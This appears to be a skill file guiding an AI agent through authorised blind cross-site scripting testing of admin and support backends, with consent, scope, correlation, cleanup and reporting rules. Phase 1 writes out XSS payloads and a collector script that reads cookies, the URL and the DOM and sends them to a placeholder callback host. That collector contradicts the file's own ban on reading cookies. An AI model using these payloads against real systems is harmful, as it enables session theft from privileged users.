---
id: blind-xss
name: Blind XSS
description: "Blind cross-site scripting in admin/reviewer backends with controlled OOB callback proof, source-IP/UA/timestamp correlation and privileged-context confirmation."
aliases: [blind-xss, bxss, blind]
triggers: [blind xss, bxss, blind cross site scripting, admin panel xss, stored blind xss, callback xss]
route: xss
---

# Blind XSS

<!-- Authority: AGENTS.md > prioritization.md > this skill. Do not weaken scope, evidence or FP gates. -->
<!-- OOB uses ONLY the user-provided Collaborator/Interactsh/XSS Hunter domain. Never self-trigger. -->
<!-- OOB consent rule: if a callback server is needed, ASK THE USER FIRST; then use the best one they approved. -->
<!-- Stop at reachability: do NOT read cookies, tokens, or customer data. -->
<!-- No destructive payloads: no keylogger on real users, no real cookie exfil, no RCE chains. -->

## When to use

Input is **stored** and rendered in a backend you cannot see: support tickets,
admin panels, logs, email previews, moderation queues, analytics dashboards, CRM
exports, internal review tools.

Also use when:

- You can inject but you cannot see where it renders.
- The render happens in a different role (admin, support, moderator).
- The render happens later (hours, days, weeks).
- A shared data store feeds multiple backend consumers (email + admin + export).

Out of scope (load the listed skill):

- Stored XSS you can see in the same UI → `stored-xss`
- Reflected-only → `reflected-xss`
- DOM-only without persistence → `dom-xss`
- Post-exploitation RCE → use the matching class skill

## Preconditions

- Scope confirmed by `runtime_preflight.py` with explicit `--scope` patterns.
- Two accounts you control (A the injector, B the observer) where possible.
- A browser you control for verification (not required for injection itself).
- **An OOB callback domain you are authorized to use.** See the OOB consent rule
  below.
- Baseline request/response for each injection point (raw, timestamped).
- Stop condition written: first correlated callback from a privileged context,
  then stop.
- Tool watchdog armed (see below).

## OOB consent rule (mandatory)

If this skill requires a callback server to receive the payload's result:

1. **Ask the user first**, before sending any callback payload.
2. List the options you would use, with pros/cons:
   - **Burp Collaborator** (if licensed / user has it)
   - **Interactsh** (ProjectDiscovery; self-hostable or public)
   - **XSS Hunter** (self-hosted or trufflesecurity)
   - **User's own VPS / domain** (preferred — no third-party exposure)
3. Only after the user approves a specific domain, record it in
   `notes/session-bootstrap.md` and proceed.
4. Never self-trigger: do not curl, browse, or resolve the callback domain
   yourself.
5. Never use a public/shared collaborator without explicit user approval.

> The "best" callback is the one the user approves. Do not pick silently.

## Tool watchdog (mandatory rule)

Any command running **more than 5 minutes** triggers:

1. Is it producing output? Inspect log, stdout,
   `ps -o pid,etime,pcpu,pmem,cmd -p <pid>`, `lsof -p <pid>`.
2. Is it stuck? No new lines in 60s, CPU ~0%, network idle.
3. **Ask the user before killing.** Report: elapsed, last output line, suspected
   cause, exact kill command.
4. On approval: `SIGTERM`, wait 10s, then `SIGKILL`.
5. Record in `notes/session-bootstrap.md`: tool, start UTC, kill UTC, reason,
   evidence path.

Applies to callback collectors, batch injectors, crawler runs.

## Phase 0 — Injection-point inventory

Common blind injection points:

- [ ] Contact-us / feedback / report-abuse forms
- [ ] Support tickets (admin/support dashboard)
- [ ] Username / profile name / display name
- [ ] HTTP headers: `User-Agent`, `Referer`, `X-Forwarded-For`
- [ ] Server logs (Nginx/Apache) viewed in a log dashboard
- [ ] Registration fields (admin user management panel)
- [ ] Error messages (developer error log viewer)
- [ ] File upload filenames + EXIF metadata (admin file manager)
- [ ] CSV / JSON / XML import fields (admin data viewer)
- [ ] Webhook URL / config fields (admin config page)
- [ ] Email / notification templates (rendered by the app)
- [ ] CRM / export pipeline fields

For each: what field, what role views it, what's the render context (HTML body,
attribute, JS string, email template, PDF).

## Phase 1 — Callback payload design

### Unique marker per injection

- [ ] One unique marker per field, endpoint, and timestamp:
      `<field>-<endpoint>-<UTC>` (e.g., `bio-u1-signup-20261202T1030Z`).
- [ ] Never reuse a marker across targets or tests.
- [ ] Record the marker in `notes/session-bootstrap.md` before injecting.

### Simple callback first

```html
<script src="https://<collab>/<marker>.js"></script>
```

### Minimal collector (`<marker>.js`)

```js
var d = document;
var payload = {
  marker: '<marker>',
  url: d.URL,
  origin: location.origin,
  cookie: d.cookie,                 // capture for evidence; do not exfil beyond collaborator
  ua: navigator.userAgent,
  dom: d.documentElement.innerHTML.substring(0, 2000)
};
fetch('https://<collab>/collect?m=<marker>&d=' + encodeURIComponent(JSON.stringify(payload)));
```

Only the collaborator logs the callback. Do not forward captured data to any
other server.

### Inline variants (if external `<script>` is blocked)

```text
"><img src=x onerror="fetch('https://<collab>/c?m=<marker>')">
"><svg onload="fetch('https://<collab>/c?m=<marker>')">
```

### Truncation-safe

Keep inline payloads short — storage fields may truncate. Prefer external
`<script src=...>` when possible.

## Phase 2 — Injection

- [ ] Send the payload to the storage point (form, API, header, filename).
- [ ] Confirm the storage accepted it (no 4xx, no silent strip).
- [ ] Re-read the storage from A's view — can you see it stored?
- [ ] Do not attempt to view the admin/support panel yourself (unless
      authorized).
- [ ] Wait. Blind XSS can fire hours/days/weeks later.

## Phase 3 — Callback correlation

When the callback lands, check:

- [ ] Source IP — target network? Admin VPN? Internal?
- [ ] User-Agent — admin/support browser? Headless renderer? Email client?
- [ ] Timestamp — correlates with the injection? With an admin session?
- [ ] Marker — matches the exact field/endpoint you injected?
- [ ] URL / DOM excerpt — which backend view executed it?
- [ ] Cookie presence — does the cookie indicate a privileged session? (do not
      exfil)

### Distinguishing real vs false

| Signal | Real | False |
| --- | --- | --- |
| Source IP | Target network / admin | Your own browser / scanner |
| User-Agent | Admin browser / backend renderer | Your scanner / curl |
| Marker | Exact field you injected | Random / shared collaborator |
| Timestamp | After injection, before cleanup | Before injection / unrelated scan |
| URL | Admin/support/backend route | Your own test page |

- [ ] A single callback with no correlation is not a finding. Correlate at least
      two signals.
- [ ] If two callbacks arrive from different sources, investigate both.

## Phase 4 — Privileged-context confirmation

- [ ] Does the callback's URL match an admin/support/backend route?
- [ ] Does the User-Agent match an admin browser or backend renderer (e.g.,
      HeadlessChrome, wkhtmltopdf)?
- [ ] Does the DOM excerpt contain admin-only UI (menus, moderation controls)?
- [ ] Does the cookie indicate a privileged session (do not exfil; check the
      name only)?
- [ ] Correlate with B's view if you have a second account in the same role.

If you cannot confirm the context is privileged, downgrade to OBSERVATION until
you have a second correlated signal.

## Phase 5 — Impact demonstration (safe)

- [ ] Stop at reachability. Do not read cookies, tokens, or customer data.
- [ ] Do not attempt to hijack the admin session.
- [ ] Do not modify real users' data.
- [ ] If impact needs to be shown, demonstrate on your own test admin account (in
      a lab or a program-provided test environment).
- [ ] Record: marker, callback log, source IP, UA, timestamp, URL, DOM excerpt
      (redacted).

## Phase 6 — Cleanup

- [ ] Delete or edit every injected payload you created (comments, profile,
      ticket).
- [ ] Note the exact storage location + timestamp in
      `notes/session-bootstrap.md`.
- [ ] If a payload persists (immutable log), request the program owner to purge.
- [ ] Never leave a live payload in production.

## High-value signals

- Callback from an internal or admin User-Agent.
- Execution reaches a privileged support or admin view.
- Multiple backend consumers (email, export, CRM) render the same field.
- No sanitization between storage and backend rendering.
- Two correlated signals (IP + UA + marker + timestamp) confirm the context.

## Evidence

- Callback log with UTC timestamp, source IP, User-Agent, marker, URL, DOM
  excerpt (redacted).
- Exact payload, request/response, storage location.
- Proof that the renderer context is privileged (route, UA, UI markers).
- Correlation table: injection time vs callback time; source IP vs target
  network.
- Cleanup confirmation.
- One-sentence impact statement and stop point.
- Redact cookies, tokens, PII; keep raw locally.

## False positives

- Callback came from your own browser or a scanner.
- Callback from a public/third-party collaborator, not the user-provided one.
- Marker not correlated to source IP, user-agent, or timestamp.
- Payload stored but stripped or non-executing in the backend.
- Email/PDF renderer blocks script execution.
- Shared collaborator hit from an unrelated scan (no unique marker).
- Admin may not have viewed the page yet — do not claim until a correlated
  callback lands.
- Callback from a CDN/preview renderer with no privileged data.

## Learning engine hooks (optional, recommended)

`during_testing` signals: `blind_payload_injected`, `blind_callback_received`,
`blind_callback_correlated`, `blind_privileged_context`,
`blind_multiple_consumers`, `blind_payload_cleaned`.

`after_finding` severity calibrated by `prioritization.md`; non-confirmed capped
at P2.

## Promotion & FP gate

- Never promote past OBSERVATION without reproducing twice from a clean session.
- Apply the ten-question FP gate in `prioritization.md` §17.3 before any report.
- Stop at the first correlated callback from a privileged context.
- No destructive payloads: no keylogger on real users, no real cookie exfil, no
  RCE chains.
- OOB uses only the user-provided Collaborator/Interactsh/XSS Hunter.
- OOB consent rule: ask before using any callback server; use the one the user
  approves.
- Clean up injected payloads; record exact storage location + timestamp.

## Reporting

State the storage location, the backend consumer, the privileged context reached,
and the impact. Include the callback log (timestamp, source IP, UA, marker, URL,
DOM excerpt redacted), the correlation table, and the cleanup confirmation.
Recommend output encoding at render time, sanitization for all backend consumers,
and a strict CSP. Note that blind XSS is essentially stored XSS against a
different victim — the fix is the same.
